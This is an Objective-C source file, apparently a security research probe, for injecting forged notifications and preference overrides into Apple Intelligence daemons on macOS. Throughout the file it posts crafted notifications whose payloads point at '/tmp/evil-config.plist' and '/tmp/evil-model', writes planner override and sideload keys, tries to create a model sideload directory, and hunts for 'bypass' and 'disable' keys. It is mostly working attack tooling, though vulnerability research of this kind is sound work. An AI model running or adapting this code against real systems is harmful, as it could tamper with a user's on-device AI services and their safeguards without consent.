// ============================================================================
// Apple Intelligence Distributed Notification Injection Probe
// Tests whether distributed notifications can influence intelligenceflowd,
// intelligencecontextd, and related daemons.
//
// Phase 18.1 — High-Impact Chain Validation
// Target: macOS 26 Tahoe on MacBook Neo (A18 Pro)
// ============================================================================

#import <Foundation/Foundation.h>
#import <CoreFoundation/CoreFoundation.h>
#import <notify.h>

// --- Darwin notification probing ---
static void probeDarwinNotifications(void) {
    printf("=== Darwin Notification Injection ===\n\n");

    // Notifications that Intelligence daemons might listen on
    const char *notifications[] = {
        // intelligenceflowd related
        "com.apple.intelligenceflow.preferencesChanged",
        "com.apple.intelligenceflow.configChanged",
        "com.apple.intelligenceflow.toolboxUpdated",
        "com.apple.intelligenceflow.resetState",
        "com.apple.intelligenceflow.reload",

        // Intelligence pipeline
        "com.apple.siri.DialogEngine.configChanged",
        "com.apple.siri.DialogEngine.preferencesChanged",
        "com.apple.humanunderstanding.configChanged",
        "com.apple.intelligencecontextd.configChanged",

        // Model/asset related
        "com.apple.MobileAsset.asset.updated",
        "com.apple.MobileAsset.asset.ready",
        "com.apple.UnifiedAssetFramework.assetUpdated",
        "com.apple.modelcatalog.modelChanged",
        "com.apple.modelcatalog.ajax.configChanged",

        // Generative AI services
        "com.apple.generativeexperiencesd.configChanged",
        "com.apple.generativeexperiencesd.credentialChanged",
        "com.apple.callintelligenced.configChanged",
        "com.apple.textcomposerd.configChanged",
        "com.apple.writingtools.configChanged",

        // Siri/assistant
        "com.apple.assistant.configChanged",
        "com.apple.assistant.backedup.configChanged",
        "com.apple.siri.generativeassistantsettings.changed",

        // General preference change notifications
        "com.apple.preferences.changed",
        "com.apple.userdefaults.changed",

        // System notifications that daemons often watch
        "com.apple.system.config.network_change",
        "com.apple.system.lowdiskspace",
        NULL
    };

    for (int i = 0; notifications[i] != NULL; i++) {
        uint32_t status = notify_post(notifications[i]);
        printf("  %-60s → %s\n", notifications[i],
               status == NOTIFY_STATUS_OK ? "POSTED" : "FAILED");
    }
    printf("\n");
}

// --- Distributed (NSDistributedNotification) probing ---
static void probeDistributedNotifications(void) {
    printf("=== NSDistributedNotification Injection ===\n\n");

    NSDistributedNotificationCenter *dnc = [NSDistributedNotificationCenter defaultCenter];

    // Notifications to post
    NSArray *notifications = @[
        // Intelligence pipeline
        @"com.apple.intelligenceflow.preferencesChanged",
        @"com.apple.intelligenceflow.configurationDidChange",
        @"com.apple.intelligenceflow.toolboxDidUpdate",
        @"com.apple.intelligenceflow.resetCache",
        @"com.apple.intelligenceflow.reloadConfiguration",

        // ToolKit related
        @"com.apple.intelligenceflow.ToolKitMonitorDidUpdate",
        @"com.apple.intelligenceflow.toolRegistrationChanged",

        // DialogEngine
        @"com.apple.siri.DialogEngine.configurationChanged",
        @"com.apple.siri.DialogEngine.suggestionWeightsChanged",

        // MobileAsset
        @"com.apple.MobileAsset.assetAvailable",
        @"com.apple.UnifiedAssetFramework.catalogUpdated",

        // Model catalog
        @"com.apple.modelcatalog.modelAvailable",
        @"com.apple.modelcatalog.sideloadPathChanged",

        // Generative
        @"com.apple.generativeexperiencesd.credentialRefresh",
        @"com.apple.writingtools.modelReady",

        // Context
        @"com.apple.intelligencecontextd.contextInvalidated",
        @"com.apple.intelligencecontextd.screenCaptureReady",

        // System-level
        @"NSUserDefaultsDidChangeNotification",
        @"com.apple.LaunchServices.applicationRegistered",
    ];

    for (NSString *name in notifications) {
        // Post with userInfo containing attacker-controlled data
        NSDictionary *userInfo = @{
            @"source": @"external",
            @"timestamp": @([[NSDate date] timeIntervalSince1970]),
            @"configPath": @"/tmp/evil-config.plist",
            @"modelPath": @"/tmp/evil-model",
            @"assetURL": @"file:///tmp/evil-asset"
        };

        @try {
            [dnc postNotificationName:name
                               object:nil
                             userInfo:userInfo
                   deliverImmediately:YES];
            printf("  %-60s → POSTED (with userInfo)\n", [name UTF8String]);
        } @catch (NSException *e) {
            printf("  %-60s → EXCEPTION: %s\n", [name UTF8String],
                   [[e reason] UTF8String]);
        }
    }
    printf("\n");
}

// --- CFNotificationCenter probing ---
static void probeCFNotifications(void) {
    printf("=== CFNotificationCenter (Darwin) Injection ===\n\n");

    CFNotificationCenterRef center = CFNotificationCenterGetDarwinNotifyCenter();

    // Post Darwin notifications via CF
    NSArray *names = @[
        @"com.apple.intelligenceflow.reload",
        @"com.apple.MobileAsset.asset.available",
        @"com.apple.siri.settingsChanged",
        @"com.apple.assistant.settingsChanged",
    ];

    for (NSString *name in names) {
        CFNotificationCenterPostNotification(
            center,
            (__bridge CFStringRef)name,
            NULL,
            NULL,
            true);
        printf("  %-60s → POSTED\n", [name UTF8String]);
    }
    printf("\n");
}

// --- Monitor for responses to our notifications ---
static void monitorResponses(int seconds) {
    printf("=== Monitoring for daemon responses (%ds) ===\n\n", seconds);

    // Register observers for common response patterns
    NSDistributedNotificationCenter *dnc = [NSDistributedNotificationCenter defaultCenter];

    __block int received = 0;

    // Watch for ANY notification from Intelligence daemons
    id observer = [dnc addObserverForName:nil
                                   object:nil
                                    queue:[NSOperationQueue mainQueue]
                               usingBlock:^(NSNotification *note) {
        NSString *name = note.name;
        // Filter to Intelligence-related
        if ([name containsString:@"intelligence"] ||
            [name containsString:@"Intelligence"] ||
            [name containsString:@"siri"] ||
            [name containsString:@"Siri"] ||
            [name containsString:@"assistant"] ||
            [name containsString:@"ModelAsset"] ||
            [name containsString:@"MobileAsset"] ||
            [name containsString:@"generative"] ||
            [name containsString:@"dialogengine"] ||
            [name containsString:@"DialogEngine"] ||
            [name containsString:@"toolbox"] ||
            [name containsString:@"ToolBox"] ||
            [name containsString:@"modelcatalog"]) {
            received++;
            printf("  [RESPONSE] %s (object: %s)\n",
                   [name UTF8String],
                   [note.object description] ? [[note.object description] UTF8String] : "(nil)");
            if (note.userInfo) {
                printf("    userInfo: %s\n", [[note.userInfo description] UTF8String]);
            }
        }
    }];

    // Also monitor Darwin notifications for state changes
    int token = 0;
    notify_register_dispatch("com.apple.intelligenceflow",
                            &token,
                            dispatch_get_main_queue(),
                            ^(int t) {
        printf("  [DARWIN] com.apple.intelligenceflow state changed\n");
        received++;
    });

    // Run loop
    NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:seconds];
    while ([[NSDate date] compare:deadline] == NSOrderedAscending) {
        [[NSRunLoop currentRunLoop] runUntilDate:
            [NSDate dateWithTimeIntervalSinceNow:0.1]];
    }

    [dnc removeObserver:observer];
    notify_cancel(token);

    printf("\n  Total responses received: %d\n\n", received);
}

// --- Check what daemons are listening for notifications ---
static void checkDaemonListeners(void) {
    printf("=== Intelligence Daemon Notification Listeners ===\n\n");

    // Check which Intelligence daemons are running
    NSArray *daemons = @[
        @"intelligenceflowd",
        @"intelligencecontextd",
        @"callintelligenced",
        @"textcomposerd",
        @"generativeexperiencesd",
        @"writingtools",
        @"assistantd",
        @"siriactionsd",
        @"siriknowledged",
        @"modelcatalogd",
        @"aned",
        @"aonsensed",
        @"alwaysonexclavesd"
    ];

    for (NSString *daemon in daemons) {
        NSPipe *pipe = [NSPipe pipe];
        NSTask *task = [[NSTask alloc] init];
        task.executableURL = [NSURL fileURLWithPath:@"/usr/bin/pgrep"];
        task.arguments = @[@"-la", daemon];
        task.standardOutput = pipe;
        task.standardError = [NSPipe pipe];
        @try {
            [task launch];
            [task waitUntilExit];
            NSData *data = [[pipe fileHandleForReading] readDataToEndOfFile];
            NSString *output = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
            if (output.length > 0) {
                printf("  %-30s → RUNNING: %s\n", [daemon UTF8String],
                       [[output stringByTrimmingCharactersInSet:
                         [NSCharacterSet whitespaceAndNewlineCharacterSet]] UTF8String]);
            } else {
                printf("  %-30s → not running\n", [daemon UTF8String]);
            }
        } @catch (NSException *e) {
            printf("  %-30s → error\n", [daemon UTF8String]);
        }
    }
    printf("\n");
}

// --- Test MobileAsset override injection ---
static void probeMobileAssetOverrides(void) {
    printf("=== MobileAsset Override Mechanism Probing ===\n\n");

    // Check MobileAsset directories
    NSArray *paths = @[
        @"/Library/Assets",
        @"/System/Library/AssetsV2",
        @"/private/var/MobileAsset",
        @"/private/var/db/com.apple.mobileasset",
        @"/private/var/db/com.apple.modelcatalog",
        @"/private/var/db/com.apple.modelcatalog/sideload",
        @"/Library/Caches/com.apple.MobileAsset",
    ];

    NSFileManager *fm = [NSFileManager defaultManager];
    for (NSString *path in paths) {
        BOOL isDir = NO;
        BOOL exists = [fm fileExistsAtPath:path isDirectory:&isDir];
        NSDictionary *attrs = [fm attributesOfItemAtPath:path error:nil];
        NSString *perms = attrs[NSFilePosixPermissions] ?
            [NSString stringWithFormat:@"%lo", [attrs[NSFilePosixPermissions] longValue]] : @"?";
        NSString *owner = attrs[NSFileOwnerAccountName] ?: @"?";

        if (exists && isDir) {
            NSArray *contents = [fm contentsOfDirectoryAtPath:path error:nil];
            printf("  %-55s → DIR (%s:%s) [%lu items]\n", [path UTF8String],
                   [owner UTF8String], [perms UTF8String],
                   (unsigned long)contents.count);
            // Show first few items
            for (NSString *item in [contents subarrayWithRange:
                    NSMakeRange(0, MIN(5, contents.count))]) {
                printf("    - %s\n", [item UTF8String]);
            }
            if (contents.count > 5) {
                printf("    ... and %lu more\n", (unsigned long)(contents.count - 5));
            }
        } else if (exists) {
            printf("  %-55s → FILE (%s:%s)\n", [path UTF8String],
                   [owner UTF8String], [perms UTF8String]);
        } else {
            printf("  %-55s → NOT FOUND\n", [path UTF8String]);
        }
    }

    // Check user-writable asset paths
    printf("\n--- User-writable paths ---\n");
    NSArray *userPaths = @[
        [NSHomeDirectory() stringByAppendingPathComponent:@"Library/Assets"],
        [NSHomeDirectory() stringByAppendingPathComponent:@"Library/Caches/com.apple.MobileAsset"],
        [NSHomeDirectory() stringByAppendingPathComponent:@"Library/Group Containers"],
    ];

    for (NSString *path in userPaths) {
        BOOL isDir = NO;
        BOOL exists = [fm fileExistsAtPath:path isDirectory:&isDir];
        BOOL writable = [fm isWritableFileAtPath:path];
        if (exists) {
            NSArray *contents = isDir ? [fm contentsOfDirectoryAtPath:path error:nil] : nil;
            printf("  %-55s → %s %s [%lu items]\n", [path UTF8String],
                   exists ? "EXISTS" : "MISSING",
                   writable ? "WRITABLE" : "read-only",
                   (unsigned long)(contents ? contents.count : 0));
        } else {
            printf("  %-55s → NOT FOUND\n", [path UTF8String]);
        }
    }

    // Check model sideload path
    printf("\n--- Model sideload path (from sandbox analysis) ---\n");
    NSString *sideloadPath = @"/private/var/db/com.apple.modelcatalog/sideload";
    BOOL sideloadExists = [fm fileExistsAtPath:sideloadPath isDirectory:NULL];
    BOOL sideloadWritable = [fm isWritableFileAtPath:sideloadPath];
    printf("  %s: exists=%s writable=%s\n",
           [sideloadPath UTF8String],
           sideloadExists ? "YES" : "NO",
           sideloadWritable ? "YES" : "NO");

    // Try to create sideload directory
    if (!sideloadExists) {
        NSError *err = nil;
        BOOL created = [fm createDirectoryAtPath:sideloadPath
                     withIntermediateDirectories:YES
                                      attributes:nil
                                           error:&err];
        printf("  Attempt to create sideload dir: %s (err: %s)\n",
               created ? "SUCCESS" : "FAILED",
               err ? [[err localizedDescription] UTF8String] : "none");
    }

    // Check MobileAsset preference domains
    printf("\n--- MobileAsset preference domains ---\n");
    NSArray *assetDomains = @[
        @"com.apple.MobileAsset",
        @"com.apple.UnifiedAssetFramework",
        @"com.apple.modelcatalog.ajax",
        @"com.apple.modelcatalog",
    ];

    for (NSString *domain in assetDomains) {
        NSArray *keys = (__bridge_transfer NSArray *)
            CFPreferencesCopyKeyList((__bridge CFStringRef)domain,
                                    kCFPreferencesCurrentUser,
                                    kCFPreferencesAnyHost);
        printf("  %-45s → %lu keys\n", [domain UTF8String],
               (unsigned long)(keys ? keys.count : 0));

        // Show keys
        for (NSString *key in keys ?: @[]) {
            id val = (__bridge_transfer id)
                CFPreferencesCopyValue((__bridge CFStringRef)key,
                                      (__bridge CFStringRef)domain,
                                      kCFPreferencesCurrentUser,
                                      kCFPreferencesAnyHost);
            printf("    %s = %s\n", [key UTF8String],
                   [[val description] UTF8String] ?: "(nil)");
        }
    }

    // Test writing to MobileAsset prefs
    printf("\n--- Test writing to asset preference domains ---\n");
    for (NSString *domain in assetDomains) {
        NSUserDefaults *ud = [[NSUserDefaults alloc] initWithSuiteName:domain];
        NSString *marker = [NSString stringWithFormat:@"test-%d",
                           (int)[[NSDate date] timeIntervalSince1970]];
        [ud setObject:marker forKey:@"testMarker_phase18"];
        [ud synchronize];

        NSString *readback = [ud stringForKey:@"testMarker_phase18"];
        printf("  %-45s → write: %s, readback: %s\n",
               [domain UTF8String],
               readback ? "SUCCESS" : "FAILED",
               [readback UTF8String] ?: "(nil)");

        // Cleanup
        [ud removeObjectForKey:@"testMarker_phase18"];
        [ud synchronize];
    }

    printf("\n");
}

// --- Test Intelligence planner override via MobileAsset ---
static void probePlannerOverrides(void) {
    printf("=== Intelligence Planner Override (UAF.Sage.IFPlannerOverrides) ===\n\n");

    // From Phase 5.2: planner uses MobileAsset overrides
    // UAF.Sage.IFPlannerOverrides — check if we can inject

    // Check UAF asset catalog
    printf("--- Checking UnifiedAssetFramework paths ---\n");
    NSFileManager *fm = [NSFileManager defaultManager];

    NSArray *uafPaths = @[
        @"/System/Library/AssetsV2/com_apple_MobileAsset_UAF",
        @"/Library/Assets/com_apple_MobileAsset_UAF",
        @"/private/var/MobileAsset/AssetsV2/com_apple_MobileAsset_UAF",
        [NSHomeDirectory() stringByAppendingPathComponent:
            @"Library/Assets/com_apple_MobileAsset_UAF"],
    ];

    for (NSString *path in uafPaths) {
        BOOL isDir = NO;
        BOOL exists = [fm fileExistsAtPath:path isDirectory:&isDir];
        if (exists) {
            NSArray *contents = isDir ? [fm contentsOfDirectoryAtPath:path error:nil] : nil;
            printf("  %-65s → %s [%lu items]\n", [path UTF8String],
                   isDir ? "DIR" : "FILE", (unsigned long)(contents ? contents.count : 0));
        } else {
            printf("  %-65s → NOT FOUND\n", [path UTF8String]);
        }
    }

    // Check for planner override assets
    printf("\n--- Searching for planner override assets ---\n");
    NSArray *searchDirs = @[
        @"/System/Library/AssetsV2",
        @"/Library/Assets",
        @"/private/var/MobileAsset",
    ];

    for (NSString *baseDir in searchDirs) {
        if (![fm fileExistsAtPath:baseDir isDirectory:NULL]) continue;

        NSDirectoryEnumerator *enumerator = [fm enumeratorAtPath:baseDir];
        NSString *file;
        int count = 0;
        while ((file = [enumerator nextObject]) && count < 50) {
            if ([file.lowercaseString containsString:@"sage"] ||
                [file.lowercaseString containsString:@"planner"] ||
                [file.lowercaseString containsString:@"ifplanner"]) {
                printf("  %s/%s\n", [baseDir UTF8String], [file UTF8String]);
                count++;
            }
            // Don't recurse too deep
            if ([[file pathComponents] count] > 4) {
                [enumerator skipDescendants];
            }
        }
    }

    // Check com.apple.UnifiedAssetFramework preferences for override config
    printf("\n--- UAF preferences (overrides config) ---\n");
    NSUserDefaults *uafUD = [[NSUserDefaults alloc]
        initWithSuiteName:@"com.apple.UnifiedAssetFramework"];
    NSDictionary *uafDict = [uafUD dictionaryRepresentation];

    int printed = 0;
    for (NSString *key in [uafDict allKeys]) {
        if ([key containsString:@"sage"] || [key containsString:@"Sage"] ||
            [key containsString:@"planner"] || [key containsString:@"Planner"] ||
            [key containsString:@"override"] || [key containsString:@"Override"] ||
            [key containsString:@"sideload"] || [key containsString:@"Sideload"]) {
            printf("  %s = %s\n", [key UTF8String],
                   [[uafDict[key] description] UTF8String]);
            printed++;
        }
    }
    if (printed == 0) {
        printf("  (no planner/override/sideload keys found)\n");
    }

    // Test: can we write override-related keys?
    printf("\n--- Test writing planner override preferences ---\n");
    NSArray *overrideKeys = @[
        @"UAF.Sage.IFPlannerOverrides",
        @"IFPlannerOverrides",
        @"SagePlannerOverrides",
        @"plannerOverridesPath",
        @"sideloadModelPath",
    ];

    for (NSString *key in overrideKeys) {
        [uafUD setObject:@"/tmp/evil-overrides.plist" forKey:key];
        [uafUD synchronize];
        NSString *readback = [uafUD stringForKey:key];
        printf("  %-40s → write: %s\n", [key UTF8String],
               readback ? "SUCCESS" : "FAILED");
        [uafUD removeObjectForKey:key];
        [uafUD synchronize];
    }

    // Also test intelligenceflow domain for planner keys
    printf("\n--- intelligenceflow planner preferences ---\n");
    NSUserDefaults *ifUD = [[NSUserDefaults alloc]
        initWithSuiteName:@"com.apple.intelligenceflow"];

    NSArray *plannerKeys = @[
        @"plannerType",
        @"agenticPlannerEnabled",
        @"plannerModelOverride",
        @"plannerOverrides",
        @"plannerMaxSteps",
        @"plannerToolTimeout",
        @"IFPlannerOverrides",
    ];

    for (NSString *key in plannerKeys) {
        [ifUD setObject:@"injected" forKey:key];
        [ifUD synchronize];
        NSString *readback = [ifUD stringForKey:key];
        printf("  com.apple.intelligenceflow.%-30s → write: %s\n",
               [key UTF8String], readback ? "SUCCESS" : "FAILED");
        [ifUD removeObjectForKey:key];
        [ifUD synchronize];
    }

    printf("\n");
}

// --- Enumerate ALL preference domains consumed by Intelligence daemons ---
static void enumerateIntelligencePrefs(void) {
    printf("=== Comprehensive Intelligence Preference Domain Enumeration ===\n\n");

    // All domains found in sandbox profiles and binary analysis
    NSArray *domains = @[
        // Core Intelligence
        @"com.apple.intelligenceflow",
        @"com.apple.siri.DialogEngine",
        @"com.apple.humanunderstanding",

        // Siri / Assistant
        @"com.apple.assistant",
        @"com.apple.assistant.backedup",
        @"com.apple.assistant.support",
        @"com.apple.Siri",
        @"com.apple.siri",
        @"com.apple.siri.generativeassistantsettings",
        @"com.apple.SiriTTS",

        // Generative AI
        @"com.apple.generativeexperiencesd",
        @"com.apple.callintelligenced",
        @"com.apple.textcomposerd",
        @"com.apple.writingtools",
        @"com.apple.WritingTools",

        // Model / Asset
        @"com.apple.modelcatalog.ajax",
        @"com.apple.modelcatalog",
        @"com.apple.UnifiedAssetFramework",
        @"com.apple.MobileAsset",

        // Availability / Feature flags
        @"com.apple.gms.availability",
        @"com.apple.FeatureFlags",

        // Context
        @"com.apple.intelligencecontextd",
        @"com.apple.uiintelligencesupport",

        // Inference
        @"com.apple.GenerativeFunctions.GenerativeFunctionsInstrumentation",

        // Neural engine
        @"com.apple.appleneuralengine",
        @"com.apple.aned",
    ];

    NSFileManager *fm = [NSFileManager defaultManager];
    int writableCount = 0;
    int existingKeysTotal = 0;

    for (NSString *domain in domains) {
        // Check existing keys
        NSArray *keys = (__bridge_transfer NSArray *)
            CFPreferencesCopyKeyList((__bridge CFStringRef)domain,
                                    kCFPreferencesCurrentUser,
                                    kCFPreferencesAnyHost);
        int keyCount = (int)(keys ? keys.count : 0);

        // Test write access
        NSUserDefaults *ud = [[NSUserDefaults alloc] initWithSuiteName:domain];
        NSString *marker = [NSString stringWithFormat:@"enum-%d",
                           (int)[[NSDate date] timeIntervalSince1970]];
        [ud setObject:marker forKey:@"__phase18_enum_test"];
        [ud synchronize];
        NSString *readback = [ud stringForKey:@"__phase18_enum_test"];
        BOOL writable = (readback != nil);
        [ud removeObjectForKey:@"__phase18_enum_test"];
        [ud synchronize];

        if (writable) writableCount++;
        existingKeysTotal += keyCount;

        // Check if plist exists
        NSString *plistPath = [NSString stringWithFormat:
            @"%@/Library/Preferences/%@.plist", NSHomeDirectory(), domain];
        BOOL plistExists = [fm fileExistsAtPath:plistPath];

        printf("  %-60s → %3d keys | write: %s | plist: %s\n",
               [domain UTF8String], keyCount,
               writable ? "YES" : "NO ",
               plistExists ? "exists" : "  -   ");

        // Show interesting keys (security/debug/override related)
        for (NSString *key in keys ?: @[]) {
            NSString *lk = key.lowercaseString;
            if ([lk containsString:@"disable"] || [lk containsString:@"debug"] ||
                [lk containsString:@"override"] || [lk containsString:@"bypass"] ||
                [lk containsString:@"test"] || [lk containsString:@"allow"] ||
                [lk containsString:@"enable"] || [lk containsString:@"force"] ||
                [lk containsString:@"skip"] || [lk containsString:@"mock"]) {
                id val = (__bridge_transfer id)
                    CFPreferencesCopyValue((__bridge CFStringRef)key,
                                          (__bridge CFStringRef)domain,
                                          kCFPreferencesCurrentUser,
                                          kCFPreferencesAnyHost);
                printf("    [!] %s = %s\n", [key UTF8String],
                       [[val description] UTF8String] ?: "(nil)");
            }
        }
    }

    printf("\n  SUMMARY: %d/%lu domains writable, %d existing keys total\n\n",
           writableCount, (unsigned long)domains.count, existingKeysTotal);
}

static void usage(void) {
    printf("Usage: intel_notification_inject <command>\n\n");
    printf("Commands:\n");
    printf("  darwin      — Post Darwin notifications targeting Intelligence daemons\n");
    printf("  distributed — Post NSDistributedNotifications with crafted userInfo\n");
    printf("  cf          — Post CFNotificationCenter notifications\n");
    printf("  monitor     — Monitor for daemon responses (10s)\n");
    printf("  daemons     — Check which Intelligence daemons are running\n");
    printf("  assets      — Probe MobileAsset override mechanism\n");
    printf("  planner     — Probe Intelligence planner override injection\n");
    printf("  prefs       — Enumerate ALL Intelligence preference domains\n");
    printf("  all         — Run all probes in sequence\n");
}

int main(int argc, const char *argv[]) {
    @autoreleasepool {
        if (argc < 2) { usage(); return 1; }

        NSString *cmd = [NSString stringWithUTF8String:argv[1]];

        if ([cmd isEqualToString:@"darwin"]) {
            probeDarwinNotifications();
        } else if ([cmd isEqualToString:@"distributed"]) {
            probeDistributedNotifications();
        } else if ([cmd isEqualToString:@"cf"]) {
            probeCFNotifications();
        } else if ([cmd isEqualToString:@"monitor"]) {
            monitorResponses(10);
        } else if ([cmd isEqualToString:@"daemons"]) {
            checkDaemonListeners();
        } else if ([cmd isEqualToString:@"assets"]) {
            probeMobileAssetOverrides();
        } else if ([cmd isEqualToString:@"planner"]) {
            probePlannerOverrides();
        } else if ([cmd isEqualToString:@"prefs"]) {
            enumerateIntelligencePrefs();
        } else if ([cmd isEqualToString:@"all"]) {
            checkDaemonListeners();
            enumerateIntelligencePrefs();
            probeMobileAssetOverrides();
            probePlannerOverrides();
            probeDarwinNotifications();
            probeDistributedNotifications();
            probeCFNotifications();
            printf("[*] Monitoring for responses (10s)...\n");
            monitorResponses(10);
        } else {
            usage();
            return 1;
        }
    }
    return 0;
}
